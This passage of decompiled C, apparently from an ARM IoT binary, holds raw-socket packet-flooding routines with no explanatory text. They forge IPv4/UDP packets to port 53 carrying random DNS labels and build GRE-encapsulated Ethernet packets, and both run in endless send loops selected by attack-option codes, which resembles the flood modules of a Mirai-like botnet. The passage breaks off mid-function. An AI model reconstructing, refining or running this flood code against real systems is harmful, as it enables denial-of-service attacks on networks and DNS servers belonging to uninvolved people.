  FUN_0000af10(5,DAT_0000b034);
  FUN_0000af10(6,DAT_0000b038);
  FUN_0000af10(7,DAT_0000b03c);
  FUN_0000af10(10,DAT_0000b040);
  FUN_0000af10(0xb,DAT_0000b044);
  FUN_0000af10(0xb,DAT_0000b048);
  return 1;
}

// ---------------------------------------------------------
// Function: FUN_0000b04c @ 0000b04c
// ---------------------------------------------------------

int FUN_0000b04c(ushort *param_1,int param_2)

{
  ushort *puVar1;
  int iVar2;
  
  if (param_2 < 2) {
    iVar2 = 0;
  }
  else {
    iVar2 = 0;
    puVar1 = param_1;
    do {
      param_2 = param_2 + -2;
      param_1 = puVar1 + 1;
      iVar2 = iVar2 + (uint)*puVar1;
      puVar1 = param_1;
    } while (1 < param_2);
  }
  if (param_2 == 1) {
    iVar2 = iVar2 + (uint)*param_1;
  }
  return iVar2;
}

// ---------------------------------------------------------
// Function: FUN_0000b084 @ 0000b084
// ---------------------------------------------------------

uint FUN_0000b084(ushort *param_1,int param_2)

{
  uint uVar1;
  
  if (0 < param_2) {
    uVar1 = 0;
    do {
      param_2 = param_2 + -1;
      uVar1 = uVar1 + *param_1;
      param_1 = param_1 + 1;
    } while (param_2 != 0);
    uVar1 = (uVar1 & 0xffff) + (uVar1 >> 0x10);
    return ~(uVar1 + (uVar1 >> 0x10) & 0xffff) & 0xffff;
  }
  return 0xffff;
}

// ---------------------------------------------------------
// Function: FUN_0000b0d0 @ 0000b0d0
// ---------------------------------------------------------

uint FUN_0000b0d0(int param_1,int param_2)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  
  *(undefined1 *)(param_1 + 0x1b) = 0;
  *(undefined1 *)(param_1 + 0x1a) = 0;
  iVar1 = FUN_0000b04c(param_1 + 0xc,8);
  iVar2 = FUN_0000b04c(param_1 + 0x14,param_2);
  uVar3 = (param_2 + 0x11) * 0x10000;
  uVar3 = iVar2 + iVar1 + (uVar3 >> 8 & 0xff00 | uVar3 >> 0x18);
  uVar3 = (uVar3 & 0xffff) + (uVar3 >> 0x10);
  return ~(uVar3 + (uVar3 >> 0x10)) & 0xffff;
}

// ---------------------------------------------------------
// Function: FUN_0000b148 @ 0000b148
// ---------------------------------------------------------

void FUN_0000b148(char *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  char *pcVar3;
  uint uVar5;
  int iVar6;
  char *pcVar7;
  char local_98 [132];
  char *pcVar4;
  
  FUN_0002c8a0(local_98,0,0x80);
  FUN_0002cb54(local_98,param_2);
  iVar1 = FUN_0002c960(local_98);
  thunk_FUN_00036770(local_98 + iVar1,DAT_0000b224,2);
  iVar1 = FUN_0002c960(local_98);
  uVar5 = 0;
  iVar6 = 0;
  if (iVar1 != 0) {
    do {
      if (local_98[uVar5] == '.') {
        iVar1 = uVar5 - iVar6;
        pcVar7 = param_1 + 1;
        *param_1 = (char)iVar1;
        if (iVar6 < (int)uVar5) {
          pcVar4 = local_98 + iVar6;
          do {
            pcVar3 = pcVar4 + 1;
            param_1 = param_1 + 1;
            *param_1 = *pcVar4;
            pcVar4 = pcVar3;
          } while (pcVar3 != local_98 + uVar5);
          iVar6 = iVar6 + iVar1;
          pcVar7 = pcVar7 + iVar1;
        }
        param_1 = pcVar7;
        iVar6 = iVar6 + 1;
      }
      uVar5 = uVar5 + 1;
      uVar2 = FUN_0002c960(local_98);
    } while (uVar5 < uVar2);
  }
  *param_1 = '\0';
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000b228 @ 0000b228
// ---------------------------------------------------------

undefined4
FUN_0000b228(undefined4 param_1,undefined4 param_2,undefined4 param_3,uint param_4,
            undefined4 param_5,undefined4 param_6,undefined4 param_7,ushort param_8,
            undefined4 param_9,ushort param_10)

{
  undefined1 uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  undefined2 uVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  undefined4 *puVar14;
  undefined4 uVar15;
  int extraout_r1;
  uint uVar16;
  uint uVar17;
  undefined1 *puVar18;
  undefined1 *puVar19;
  uint uVar20;
  undefined4 uVar21;
  uint local_20f0;
  undefined1 uStack_20c0;
  undefined1 local_20bf;
  undefined1 local_20be;
  undefined1 local_20bd;
  undefined1 local_20bc;
  undefined1 local_20bb;
  undefined1 local_20b8;
  undefined1 local_20b7;
  undefined1 local_20b6;
  undefined1 local_20b5;
  undefined1 local_20b4;
  undefined1 local_20b3;
  undefined1 local_20b2;
  undefined1 local_20b1;
  undefined1 local_20b0;
  undefined1 local_20af;
  undefined1 local_20ae;
  undefined1 local_20ad;
  undefined1 local_20ac;
  undefined1 local_20ab;
  undefined1 local_20aa;
  byte local_20a9;
  undefined1 local_20a8;
  undefined1 local_20a7;
  undefined1 local_20a6;
  undefined1 local_20a5;
  undefined1 local_20a4;
  undefined1 local_20a3;
  undefined1 local_20a2;
  undefined1 local_20a1;
  undefined1 local_20a0;
  undefined1 local_209f;
  undefined1 local_209e;
  undefined1 local_209d;
  undefined1 local_209c;
  undefined1 local_209b;
  undefined1 local_209a;
  undefined1 local_2099;
  undefined1 auStack_2098 [8152];
  undefined1 auStack_c0 [128];
  undefined2 local_40;
  ushort local_3e;
  undefined4 local_3c;
  undefined4 local_30;
  undefined4 local_2c [2];
  
  local_20f0 = (uint)param_8;
  uVar17 = (uint)param_10;
  FUN_0002c8a0(&uStack_20c0);
  local_20a2 = 0x84;
  local_209f = 1;
  local_209d = 1;
  local_209b = 1;
  local_2099 = 1;
  local_20a1 = 0;
  local_20a0 = 0;
  local_209e = 0;
  local_209c = 0;
  local_209a = 0;
  FUN_0002cb54(auStack_2098,param_1);
  iVar6 = FUN_0002c960(auStack_2098);
  iVar7 = iVar6 + 1;
  puVar19 = auStack_2098 + iVar6 + 5;
  auStack_2098[iVar7] = 0;
  auStack_2098[iVar6 + 4] = 1;
  auStack_2098[iVar6 + 2] = 1;
  auStack_2098[iVar6 + 3] = 0;
  FUN_0002cb54(puVar19,param_1);
  iVar6 = FUN_0002c960(puVar19);
  uVar3 = (undefined1)((uint)param_9 >> 0x10);
  uVar4 = (undefined1)((uint)param_9 >> 8);
  iVar8 = iVar6 + 1;
  puVar19[iVar8] = 0;
  puVar19[iVar6 + 10] = 4;
  puVar19[iVar6 + 2] = 1;
  puVar19[iVar6 + 4] = 1;
  puVar19[iVar6 + 3] = 0;
  uVar1 = (undefined1)((uint)param_9 >> 0x18);
  puVar19[iVar6 + 5] = uVar1;
  puVar19[iVar6 + 6] = uVar3;
  puVar18 = auStack_2098 + iVar8 + iVar7 + 0xe;
  puVar19[iVar6 + 7] = uVar4;
  puVar19[iVar6 + 9] = 0;
  uVar2 = (undefined1)param_9;
  puVar19[iVar6 + 8] = uVar2;
  local_2c[0] = FUN_0002e92c(param_7);
  thunk_FUN_00036770(puVar18,local_2c,4);
  iVar9 = FUN_0002c960(puVar18);
  FUN_0002c8a0(auStack_c0,0,0x80);
  puVar18 = puVar18 + iVar9;
  FUN_0000b148(auStack_c0,param_5);
  FUN_0002cb54(puVar18,auStack_c0);
  iVar10 = FUN_0002c960(puVar18);
  puVar18[iVar10 + 1] = 0;
  puVar18[iVar10 + 4] = 1;
  puVar18[iVar10 + 2] = 2;
  puVar18[iVar10 + 3] = 0;
  puVar18[iVar10 + 5] = uVar1;
  puVar18[iVar10 + 6] = uVar3;
  puVar18[iVar10 + 7] = uVar4;
  puVar18[iVar10 + 8] = uVar2;
  FUN_0002c8a0(auStack_c0,0,0x80);
  FUN_0000b148(auStack_c0,param_6);
  iVar6 = FUN_0002c960(auStack_c0);
  iVar6 = (iVar6 + 1) * 0x10000;
  puVar19 = puVar18 + iVar10 + 0xb;
  puVar18[iVar10 + 9] = (char)((uint)iVar6 >> 0x18);
  puVar18[iVar10 + 10] = (char)((uint)iVar6 >> 0x10);
  FUN_0002cb54(puVar19,auStack_c0);
  iVar6 = FUN_0002c960(puVar19);
  FUN_0002c8a0(auStack_c0,0,0x80);
  puVar19 = puVar19 + iVar6 + 1;
  FUN_0000b148(auStack_c0,param_6);
  FUN_0002cb54(puVar19,auStack_c0);
  iVar11 = FUN_0002c960(puVar19);
  puVar19[iVar11 + 1] = 0;
  puVar19[iVar11 + 5] = uVar1;
  puVar19[iVar11 + 6] = uVar3;
  puVar19[iVar11 + 7] = uVar4;
  puVar19[iVar11 + 8] = uVar2;
  puVar19[iVar11 + 2] = 1;
  puVar19[iVar11 + 4] = 1;
  puVar19[iVar11 + 10] = 4;
  puVar19[iVar11 + 3] = 0;
  puVar19[iVar11 + 9] = 0;
  local_2c[0] = FUN_0002e92c(param_7);
  thunk_FUN_00036770(puVar19 + iVar11 + 0xb,local_2c,4);
  iVar12 = FUN_0002c960(puVar19 + iVar11 + 0xb);
  local_30 = 1;
  iVar13 = FUN_0002f5b8(2,3,0x11);
  if (iVar13 < 0) {
    FUN_000297cc(DAT_0000b8d0);
  }
  uVar20 = iVar12 + iVar9 + iVar7 + iVar8 + iVar10 + 1 + iVar6 + 1 + iVar11 + 1;
  uVar16 = uVar20 * 0x10000 + 0x4a0000;
  uStack_20c0 = 0x45;
  local_3e = (ushort)(param_4 >> 8) | (ushort)((param_4 & 0xff) << 8);
  local_20be = (undefined1)(uVar16 >> 0x18);
  local_20bd = (undefined1)(uVar16 >> 0x10);
  local_20bf = 0;
  local_40 = 2;
  local_3c = param_2;
  uVar5 = FUN_00030f88();
  iVar6 = ((uVar20 & 0xffff) + 0x36) * 0x10000;
  local_20a7 = (undefined1)((uint)iVar6 >> 0x10);
  local_20bb = (undefined1)uVar5;
  local_20b3 = (undefined1)((uint)param_3 >> 8);
  local_20b2 = (undefined1)((uint)param_3 >> 0x10);
  local_20b8 = 0x6e;
  local_20b7 = 0x11;
  local_20b1 = (undefined1)((uint)param_3 >> 0x18);
  local_20af = (undefined1)((uint)param_2 >> 8);
  local_20ae = (undefined1)((uint)param_2 >> 0x10);
  local_20bc = (undefined1)((ushort)uVar5 >> 8);
  local_20ad = (undefined1)((uint)param_2 >> 0x18);
  local_20b4 = (undefined1)param_3;
  local_20b0 = (undefined1)param_2;
  local_20ac = 0;
  local_20ab = 0x35;
  local_20a8 = (undefined1)((uint)iVar6 >> 0x18);
  local_20aa = (char)(param_4 >> 8);
  local_20a9 = (byte)(param_4 >> 0x10) | (byte)param_4;
  uVar5 = FUN_0000b084(&uStack_20c0,0x1c);
  iVar7 = (uVar16 >> 0x10) - 0x14;
  local_20b5 = (undefined1)((ushort)uVar5 >> 8);
  local_20b6 = (undefined1)uVar5;
  uVar5 = FUN_0000b0d0(&uStack_20c0,iVar7);
  local_20a5 = (undefined1)((ushort)uVar5 >> 8);
  local_20a6 = (undefined1)uVar5;
  iVar6 = FUN_0002f570(iVar13,0,3,&local_30,4);
  if (iVar6 < 0) {
    FUN_000297cc(DAT_0000b8d4);
                    /* WARNING: Subroutine does not return */
    FUN_000317dc(0xffffffff);
  }
  if (local_20f0 == 0) {
    uVar15 = FUN_00030f88();
    FUN_000282dc(uVar15,0xffff - uVar17);
    local_20f0 = extraout_r1 + 1U & 0xffff;
  }
  if (uVar17 != 0) {
    uVar20 = 0;
    do {
      while( true ) {
        iVar6 = (local_20f0 + uVar20) * 0x10000;
        local_20a3 = (undefined1)((uint)iVar6 >> 0x10);
        local_20a4 = (undefined1)((uint)iVar6 >> 0x18);
        uVar5 = FUN_0000b0d0(&uStack_20c0,iVar7);
        local_20a5 = (undefined1)((ushort)uVar5 >> 8);
        local_20a6 = (undefined1)uVar5;
        iVar6 = FUN_0002f4e8(iVar13,&uStack_20c0,uVar16 >> 0x10,0,&local_40,0x10);
        if (-1 < iVar6) break;
        puVar14 = (undefined4 *)FUN_0002933c();
        uVar21 = *puVar14;
        uVar15 = FUN_0002d104(uVar21);
        FUN_00029984(DAT_0000b8cc,uVar21,uVar15);
        uVar20 = uVar20 + 1;
        if (uVar20 == uVar17) goto LAB_0000b86c;
      }
      uVar20 = uVar20 + 1;
    } while (uVar20 != uVar17);
  }
LAB_0000b86c:
  FUN_00032800(iVar13);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0000b8d8 @ 0000b8d8
// ---------------------------------------------------------

undefined4
FUN_0000b8d8(undefined4 param_1,undefined4 param_2,uint param_3,undefined4 param_4,
            undefined4 param_5,undefined4 param_6,undefined2 param_7,undefined4 param_8,
            ushort param_9,undefined2 param_10)

{
  undefined2 uVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 uVar4;
  uint uVar5;
  undefined4 uVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  uint local_215c;
  undefined1 local_213c;
  undefined1 local_213b;
  undefined1 local_213a;
  undefined1 local_2139;
  undefined1 local_2138;
  undefined1 local_2137;
  undefined1 local_2134;
  undefined1 local_2133;
  undefined1 local_2132;
  undefined1 local_2131;
  undefined1 local_2130;
  undefined1 local_212f;
  undefined1 local_212e;
  undefined1 local_212d;
  undefined1 local_212c;
  undefined1 local_212b;
  undefined1 local_212a;
  undefined1 local_2129;
  undefined1 local_2128;
  undefined1 local_2127;
  undefined1 local_2126;
  undefined1 local_2125;
  undefined1 local_2124;
  undefined1 local_2123;
  undefined1 local_2122;
  undefined1 local_2121;
  undefined1 local_2120;
  undefined1 local_211f;
  undefined1 local_211e;
  undefined1 local_211d;
  undefined1 local_211c;
  undefined1 local_211b;
  char acStack_2114 [8152];
  char local_13c [9];
  undefined1 auStack_133 [119];
  undefined1 auStack_bc [128];
  undefined2 local_3c;
  undefined2 local_3a;
  undefined4 local_38;
  undefined4 local_2c [2];
  
  local_215c = param_3;
  if (param_3 == 0) {
    iVar2 = FUN_00030f88();
    local_215c = iVar2 + ((int)((longlong)DAT_0000bde4 * (longlong)iVar2 >> 0x2d) - (iVar2 >> 0x1f))
                         * -0xfbff + 1U & 0xffff;
  }
  iVar7 = 1;
  FUN_0002c8a0(&local_213c,0,0x2000);
  local_211e = 1;
  local_211d = 0;
  local_211c = 0;
  local_211b = 1;
  FUN_0002c8a0(auStack_bc,0,0x80);
  FUN_0002c8a0(local_13c,0,0x80);
  FUN_0000b148(auStack_bc,param_4);
  local_13c[0] = '\b';
  iVar2 = FUN_00030fa0();
  local_13c[1] = (char)iVar2 +
                 ((char)(int)((longlong)DAT_0000bddc * (longlong)iVar2 >> 0x23) -
                 (char)(iVar2 >> 0x1f)) * -0x1a + 'a';
  do {
    iVar2 = FUN_00030fa0();
    iVar7 = iVar7 + 1;
    local_13c[iVar7] =
         (char)iVar2 +
         ((char)(int)((longlong)DAT_0000bddc * (longlong)iVar2 >> 0x23) - (char)(iVar2 >> 0x1f)) *
         -0x1a + 'a';
  } while (iVar7 != 8);
  FUN_0002cb54(auStack_133,auStack_bc);
  FUN_0002cb54(acStack_2114,local_13c);
  iVar2 = FUN_0002c960(acStack_2114);
  uVar8 = iVar2 + 1;
  acStack_2114[uVar8] = '\0';
  acStack_2114[iVar2 + 4] = '\x01';
  acStack_2114[iVar2 + 2] = '\x01';
  acStack_2114[iVar2 + 3] = '\0';
  local_2c[0] = 1;
  uVar1 = FUN_00030f88();
  local_2120 = (undefined1)uVar1;
  local_211f = (undefined1)((ushort)uVar1 >> 8);
  iVar2 = FUN_0002f5b8(2,3,0x11);
  if (iVar2 < 0) {
    FUN_000297cc(DAT_0000bde8);
  }
  uVar5 = uVar8 * 0x10000 + 0x2c0000;
  uVar9 = local_215c >> 8 | (local_215c & 0xff) << 8;
  local_213c = 0x45;
  local_213b = 0;
  local_213a = (undefined1)(uVar5 >> 0x18);
  local_2139 = (undefined1)(uVar5 >> 0x10);
  local_3a = (undefined2)uVar9;
  local_3c = 2;
  local_38 = param_2;
  uVar1 = FUN_00030f88();
  iVar7 = ((uVar8 & 0xffff) + 0x18) * 0x10000;
  local_2137 = (undefined1)uVar1;
  local_2123 = (undefined1)((uint)iVar7 >> 0x10);
  local_212f = (undefined1)((uint)param_1 >> 8);
  local_212e = (undefined1)((uint)param_1 >> 0x10);
  local_2134 = 0x6e;
  local_2133 = 0x11;
  local_212b = (undefined1)((uint)param_2 >> 8);
  local_212d = (undefined1)((uint)param_1 >> 0x18);
  local_212a = (undefined1)((uint)param_2 >> 0x10);
  local_2138 = (undefined1)((ushort)uVar1 >> 8);
  local_2129 = (undefined1)((uint)param_2 >> 0x18);
  local_2130 = (undefined1)param_1;
  local_212c = (undefined1)param_2;
  local_2125 = 0x35;
  local_2127 = (undefined1)(uVar9 >> 8);
  local_2126 = 0;
  local_2124 = (undefined1)((uint)iVar7 >> 0x18);
  local_2128 = (char)(local_215c >> 8);
  uVar1 = FUN_0000b084(&local_213c,0x1c);
  iVar10 = (uVar5 >> 0x10) - 0x14;
  local_2131 = (undefined1)((ushort)uVar1 >> 8);
  local_2132 = (undefined1)uVar1;
  uVar1 = FUN_0000b0d0(&local_213c,iVar10);
  local_2121 = (undefined1)((ushort)uVar1 >> 8);
  local_2122 = (undefined1)uVar1;
  iVar7 = FUN_0002f570(iVar2,0,3,local_2c,4);
  if (-1 < iVar7) {
    if (param_9 != 0) {
      uVar8 = 0;
      do {
        iVar7 = FUN_00030f88();
        iVar7 = iVar7 % 8 + 1;
        acStack_2114[iVar7] = acStack_2114[iVar7] + '\x01';
        uVar1 = FUN_0000b0d0(&local_213c,iVar10);
        local_2121 = (undefined1)((ushort)uVar1 >> 8);
        local_2122 = (undefined1)uVar1;
        iVar7 = FUN_0002f4e8(iVar2,&local_213c,uVar5 >> 0x10,0,&local_3c,0x10);
        if (iVar7 < 0) {
          puVar3 = (undefined4 *)FUN_0002933c();
          uVar6 = *puVar3;
          uVar4 = FUN_0002d104(uVar6);
          FUN_00029984(DAT_0000bde0,uVar6,uVar4);
        }
        FUN_000326a8(0);
        FUN_0000b228(acStack_2114,param_2,param_1,local_215c,param_4,param_5,param_6,param_7,param_8
                     ,param_10);
        uVar8 = uVar8 + 1;
      } while (param_9 != uVar8);
    }
    FUN_00032800(iVar2);
    return 0;
  }
  FUN_000297cc(DAT_0000bdec);
                    /* WARNING: Subroutine does not return */
  FUN_000317dc(0xffffffff);
}

// ---------------------------------------------------------
// Function: FUN_0000bdf0 @ 0000bdf0
// ---------------------------------------------------------

int FUN_0000bdf0(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int local_14 [2];
  
  iVar1 = FUN_0002e92c();
  if ((iVar1 == -1) && (local_14[0] = iVar1, iVar2 = FUN_0002ef14(param_1), iVar2 != 0)) {
    thunk_FUN_00036770(local_14,**(undefined4 **)(iVar2 + 0x10),4);
    iVar1 = local_14[0];
  }
  return iVar1;
}

// ---------------------------------------------------------
// Function: FUN_0000be4c @ 0000be4c
// ---------------------------------------------------------

void FUN_0000be4c(undefined4 param_1,int param_2,int param_3,undefined4 param_4)

{
  undefined2 uVar1;
  undefined2 uVar2;
  undefined2 uVar3;
  undefined2 uVar4;
  undefined4 uVar5;
  undefined4 uVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  undefined4 uVar10;
  
  if (param_3 != 9) {
    return;
  }
  uVar5 = FUN_0000aacc(9,param_4,0x1a,0);
  uVar10 = *(undefined4 *)(param_2 + 4);
  uVar1 = FUN_0000ab54(9,param_4,7,0);
  uVar5 = FUN_0000bdf0(uVar5);
  uVar6 = FUN_0000aacc(9,param_4,8,0);
  uVar7 = FUN_0000aacc(9,param_4,0x1b,0);
  uVar8 = FUN_0000aacc(9,param_4,0x1c,0);
  uVar2 = FUN_0000ab54(9,param_4,0x1d,0);
  uVar9 = FUN_0000ab54(9,param_4,0x1e,0);
  uVar3 = FUN_0000ab54(9,param_4,0x1f,0);
  uVar4 = FUN_0000ab54(9,param_4,0x20,0);
  do {
    FUN_0000b8d8(uVar5,uVar10,uVar1,uVar6,uVar7,uVar8,uVar2,uVar9,uVar3,uVar4);
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_0000bfa4 @ 0000bfa4
// ---------------------------------------------------------

void FUN_0000bfa4(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  byte bVar4;
  byte bVar5;
  char cVar6;
  char cVar7;
  char cVar8;
  undefined2 uVar9;
  short sVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  undefined4 uVar19;
  int iVar20;
  ushort uVar21;
  ushort uVar22;
  undefined4 extraout_r3;
  byte *pbVar23;
  bool bVar24;
  int local_88;
  int local_84;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c [2];
  
  iVar11 = FUN_00030140(param_1,4);
  bVar4 = FUN_0000ab54(param_3,param_4,2,0);
  uVar12 = FUN_0000ab54(param_3,param_4,3,0xffff);
  bVar5 = FUN_0000ab54(param_3,param_4,4,0x40);
  cVar6 = FUN_0000ab54(param_3,param_4,5,1);
  uVar13 = FUN_0000ab54(param_3,param_4,6,0xffff);
  uVar14 = FUN_0000ab54(param_3,param_4,7,0xffff);
  iVar15 = FUN_0000ab54(param_3,param_4,0,0x200);
  cVar7 = FUN_0000ab54(param_3,param_4,1,1);
  cVar8 = FUN_0000ab54(param_3,param_4,0x13,0);
  iVar16 = FUN_0000ab54(param_3,param_4,0x19,*DAT_0000c634);
  iVar17 = FUN_0002f5b8(2,3,6);
  if (iVar17 != -1) {
    local_2c[0] = 1;
    iVar18 = FUN_0002f570(iVar17,0,3,local_2c,4);
    if (iVar18 != -1) {
      uVar1 = uVar13 & 0xffff;
      uVar2 = uVar14 & 0xffff;
      local_2c[0] = 0;
      uVar3 = uVar12 & 0xffff;
      if (param_1 != 0) {
        iVar18 = iVar15 * 0x10000;
        uVar22 = (ushort)((uint)(iVar18 + 0x1c0000) >> 8) |
                 (ushort)(byte)((uint)(iVar18 + 0x1c0000) >> 0x18);
        do {
          iVar20 = local_2c[0];
          uVar19 = FUN_00030140(0x5e6,4);
          *(undefined4 *)(iVar11 + iVar20 * 4) = uVar19;
          pbVar23 = *(byte **)(iVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar4;
          pbVar23[8] = bVar5;
          *(ushort *)(pbVar23 + 4) = (ushort)((uVar3 << 0x18) >> 0x10) | (ushort)(byte)(uVar12 >> 8)
          ;
          pbVar23[9] = 0x2f;
          bVar24 = cVar6 != '\0';
          *(int *)(pbVar23 + 0xc) = iVar16;
          if (bVar24) {
            pbVar23[6] = 0x40;
            pbVar23[7] = 0;
          }
          *(undefined4 *)(pbVar23 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 2) =
               (ushort)((uint)((iVar18 + 0x420000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar18 + 0x420000) >> 0x18);
          pbVar23[0x16] = 0x65;
          pbVar23[0x17] = 0x58;
          pbVar23[0x25] = 0;
          pbVar23[0x24] = 8;
          pbVar23[0x26] = pbVar23[0x26] & 0x4f | 0x40;
          pbVar23[0x26] = pbVar23[0x26] & 0xf5 | 5;
          pbVar23[0x27] = bVar4;
          *(ushort *)(pbVar23 + 0x28) = uVar22;
          uVar21 = uVar22;
          if (bVar24) {
            uVar21 = 0x40;
          }
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((~uVar3 << 0x18) >> 0x10) | (ushort)(byte)(~uVar3 >> 8);
          if (bVar24) {
            *(ushort *)(pbVar23 + 0x2c) = uVar21;
          }
          pbVar23[0x2e] = bVar5;
          pbVar23[0x2f] = 0x11;
          iVar20 = FUN_000207f0();
          if (cVar8 == '\0') {
            *(uint *)(pbVar23 + 0x36) = ~(iVar20 - 0x400U);
          }
          else {
            *(undefined4 *)(pbVar23 + 0x36) = *(undefined4 *)(pbVar23 + 0x10);
          }
          *(int *)(pbVar23 + 0x32) = iVar20;
          local_2c[0] = local_2c[0] + 1;
          *(ushort *)(pbVar23 + 0x3e) =
               (ushort)((uint)((iVar18 + 0x80000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar18 + 0x80000) >> 0x18);
          *(ushort *)(pbVar23 + 0x3a) =
               (ushort)((uVar1 << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(ushort *)(pbVar23 + 0x3c) =
               (ushort)((uVar2 << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
        } while (local_2c[0] < param_1);
      }
      do {
        do {
          local_84 = iVar15 + 0x42;
          local_88 = iVar15 + 8;
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar18 = local_2c[0] * 0x18 + param_2;
          iVar20 = *(int *)(iVar11 + local_2c[0] * 4);
          if (*(byte *)(iVar18 + 0x14) < 0x20) {
            uVar13 = *(uint *)(iVar18 + 0x10);
            uVar12 = FUN_000207f0();
            uVar12 = (uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                     uVar13 << 0x18) + (uVar12 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
            *(uint *)(iVar20 + 0x10) =
                 uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                 uVar12 * 0x1000000;
            if (iVar16 == -1) goto LAB_0000c578;
LAB_0000c3cc:
            if (uVar3 != 0xffff) goto LAB_0000c3dc;
LAB_0000c590:
            sVar10 = FUN_000207f0();
            *(short *)(iVar20 + 4) = sVar10;
            *(ushort *)(iVar20 + 0x2a) = ~(sVar10 - 1000U);
            if (uVar1 == 0xffff) goto LAB_0000c5b8;
LAB_0000c3e8:
            if (uVar2 != 0xffff) goto LAB_0000c3f4;
LAB_0000c5cc:
            uVar9 = FUN_000207f0();
            uVar19 = extraout_r3;
            if (cVar8 != '\0') {
              uVar19 = *(undefined4 *)(iVar20 + 0x10);
            }
            *(undefined2 *)(iVar20 + 0x3c) = uVar9;
            if (cVar8 == '\0') goto LAB_0000c5e8;
            *(undefined4 *)(iVar20 + 0x36) = uVar19;
          }
          else {
            if (iVar16 != -1) goto LAB_0000c3cc;
LAB_0000c578:
            uVar19 = FUN_000207f0();
            *(undefined4 *)(iVar20 + 0xc) = uVar19;
            if (uVar3 == 0xffff) goto LAB_0000c590;
LAB_0000c3dc:
            if (uVar1 != 0xffff) goto LAB_0000c3e8;
LAB_0000c5b8:
            uVar9 = FUN_000207f0();
            *(undefined2 *)(iVar20 + 0x3a) = uVar9;
            if (uVar2 == 0xffff) goto LAB_0000c5cc;
LAB_0000c3f4:
            if (cVar8 == '\0') {
LAB_0000c5e8:
              uVar19 = FUN_000207f0();
              *(undefined4 *)(iVar20 + 0x36) = uVar19;
            }
            else {
              *(undefined4 *)(iVar20 + 0x36) = *(undefined4 *)(iVar20 + 0x10);
            }
          }
          local_30 = FUN_000207f0();
          local_34 = FUN_000207f0();
          local_38 = FUN_000207f0();
          FUN_00027ca4(iVar20 + 0x18,&local_30,4);
          FUN_00027ca4(iVar20 + 0x1e,&local_34,4);
          FUN_00027ca4(iVar20 + 0x1c,&local_38,2);
          FUN_00027ca4(iVar20 + 0x22,(int)&local_38 + 2,2);
          if (cVar7 != '\0') {
            FUN_0002084c(iVar20 + 0x42,iVar15);
          }
          *(undefined2 *)(iVar20 + 10) = 0;
          uVar9 = FUN_0000f408(iVar20,0x14);
          *(undefined2 *)(iVar20 + 10) = uVar9;
          *(undefined2 *)(iVar20 + 0x30) = 0;
          uVar9 = FUN_0000f408(iVar20 + 0x26,0x14);
          *(undefined2 *)(iVar20 + 0x30) = uVar9;
          *(undefined2 *)(iVar20 + 0x40) = 0;
          uVar9 = FUN_0000f458(iVar20 + 0x26,iVar20 + 0x3a,*(undefined2 *)(iVar20 + 0x3e),local_88);
          iVar18 = local_2c[0] * 0x18 + param_2;
          *(undefined4 *)(iVar18 + 4) = *(undefined4 *)(iVar20 + 0x10);
          *(undefined2 *)(iVar20 + 0x40) = uVar9;
          *(undefined2 *)(local_2c[0] * 0x18 + param_2) = 2;
          *(undefined2 *)(iVar18 + 2) = 0;
          FUN_0002f4e8(iVar17,iVar20,local_84,0x4000,iVar18,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < param_1);
      } while( true );
    }
    FUN_00032800(iVar17);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000c638 @ 0000c638
// ---------------------------------------------------------

void FUN_0000c638(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  byte bVar4;
  byte bVar5;
  char cVar6;
  char cVar7;
  char cVar8;
  undefined2 uVar9;
  short sVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  undefined4 uVar19;
  int iVar20;
  ushort uVar21;
  ushort uVar22;
  undefined4 extraout_r3;
  byte *pbVar23;
  bool bVar24;
  int local_7c;
  int local_2c [2];
  
  iVar11 = FUN_00030140(param_1,4);
  bVar4 = FUN_0000ab54(param_3,param_4,2,0);
  uVar12 = FUN_0000ab54(param_3,param_4,3,0xffff);
  bVar5 = FUN_0000ab54(param_3,param_4,4,0x40);
  cVar6 = FUN_0000ab54(param_3,param_4,5,1);
  uVar13 = FUN_0000ab54(param_3,param_4,6,0xffff);
  uVar14 = FUN_0000ab54(param_3,param_4,7,0xffff);
  iVar15 = FUN_0000ab54(param_3,param_4,0,0x200);
  cVar7 = FUN_0000ab54(param_3,param_4,1,1);
  cVar8 = FUN_0000ab54(param_3,param_4,0x13,0);
  iVar16 = FUN_0000ab54(param_3,param_4,0x19,*DAT_0000cc50);
